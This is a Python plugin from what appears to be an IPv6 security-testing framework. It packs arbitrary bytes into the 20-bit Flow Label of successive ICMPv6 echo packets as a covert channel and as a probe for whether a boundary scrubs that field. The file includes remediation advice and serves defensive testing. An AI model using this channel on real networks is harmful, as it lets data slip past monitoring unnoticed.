"""IPv6 Flow Label covert channel / normalization probe (survey 2.6).

Root cause: the 20-bit Flow Label (RFC 6437) is set by the source, SHOULD be left
unchanged end to end, and is covered by no integrity check. Stateless ACLs and flow logs
commonly ignore it, so it is a ready-made covert channel: 20 bits per packet ride in a
field compliant forwarders carry verbatim and monitors rarely inspect (RFC 6437 Sec 6.1;
RFC 6294 enumerates exactly these covert-channel / inspection concerns). The same packets
double as a normalization probe: a boundary that scrubs or rewrites the Flow Label (a
recommended hardening) can be detected because the carried value does not survive the
path. This module encodes bytes across a sequence of Flow Labels so a monitor can be
tested for Flow-Label inspection and a middlebox for Flow-Label normalization.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

FLOW_LABEL_BITS = 20
FLOW_LABEL_MASK = (1 << FLOW_LABEL_BITS) - 1   # 0xFFFFF


class FlowLabelCovert(AttackPlugin):
    id = "exthdr-flowlabel-covert"
    name = "IPv6 Flow Label covert channel"
    category = "exthdr"
    aliases = ("flowlabel-covert", "flow-label", "flowlabel")
    description = (
        "Smuggle bytes across the 20-bit IPv6 Flow Label (RFC 6437) - a field forwarders "
        "carry verbatim, integrity-check never covers, and monitors rarely inspect. Doubles "
        "as a probe for a boundary that normalizes/scrubs the Flow Label."
    )
    survey_ref = "2.6"
    rfc_refs = ("RFC 6437", "RFC 6437 Sec 6.1", "RFC 6294", "RFC 8200 Sec 3")
    efficacy = (
        "A covert channel / normalization probe, not a DoS: carries data only where the path "
        "forwards the Flow Label unchanged, and only evades monitors that do not inspect it; "
        "no host impact. A boundary that scrubs the Flow Label defeats both uses."
    )
    severity = "low"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("data", "payload bytes to smuggle across the Flow Label sequence",
                         default="ptjanus6"),
            PluginOption("flowlabel",
                         "send ONE packet with this explicit 20-bit Flow Label instead of "
                         "encoding --data (hexadecimal, with or without 0x, e.g. 0xabcde)",
                         default=None),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    # -------------------------------------------------- 20-bit Flow Label chunking
    @staticmethod
    def _chunks(data: bytes) -> list[int]:
        """Pack a byte string into a sequence of 20-bit Flow Label values, MSB first."""
        if not data:
            return [0]
        bits = int.from_bytes(data, "big")
        nbits = len(data) * 8
        # round the bit length up to a whole number of 20-bit groups
        pad = (-nbits) % FLOW_LABEL_BITS
        bits <<= pad
        ngroups = (nbits + pad) // FLOW_LABEL_BITS
        out: list[int] = []
        for i in range(ngroups):
            shift = (ngroups - 1 - i) * FLOW_LABEL_BITS
            out.append((bits >> shift) & FLOW_LABEL_MASK)
        return out

    @staticmethod
    def _parse_label(raw) -> int:
        """Parse an explicit Flow Label. The 20-bit field is an opaque label, so the value
        is read as HEXADECIMAL (with or without a ``0x`` prefix) - no decimal/hex guessing -
        and masked to 20 bits. Raises ValueError on empty or non-hex input."""
        s = str(raw).strip().lower()
        if s.startswith("0x"):
            s = s[2:]
        if not s:
            raise ValueError("empty Flow Label value")
        try:
            value = int(s, 16)
        except ValueError:
            raise ValueError(f"invalid hex Flow Label: {raw!r}")
        if value < 0:
            raise ValueError("Flow Label must be non-negative")
        return value & FLOW_LABEL_MASK

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        dst = ctx.target_host("2001:db8::1")

        explicit = ctx.opt("flowlabel")
        if explicit is not None:
            labels = [self._parse_label(explicit)]
        else:
            raw = ctx.opt("data", "ptjanus6")
            data = raw.encode() if isinstance(raw, str) else bytes(raw)
            labels = self._chunks(data)

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=dst, fl=label) / ICMPv6EchoRequest(seq=i)
                for i, label in enumerate(labels)]

    def remediation(self) -> str:
        return (
            "Treat the Flow Label as untrusted at security boundaries (RFC 6437 Sec 6.1, "
            "RFC 6294): do not use it as a sole classifier for security policy, and normalize "
            "(rewrite to a hash of the 5-tuple, or zero) ingress Flow Labels so a smuggled "
            "value cannot survive the perimeter or seed a covert channel."
        )
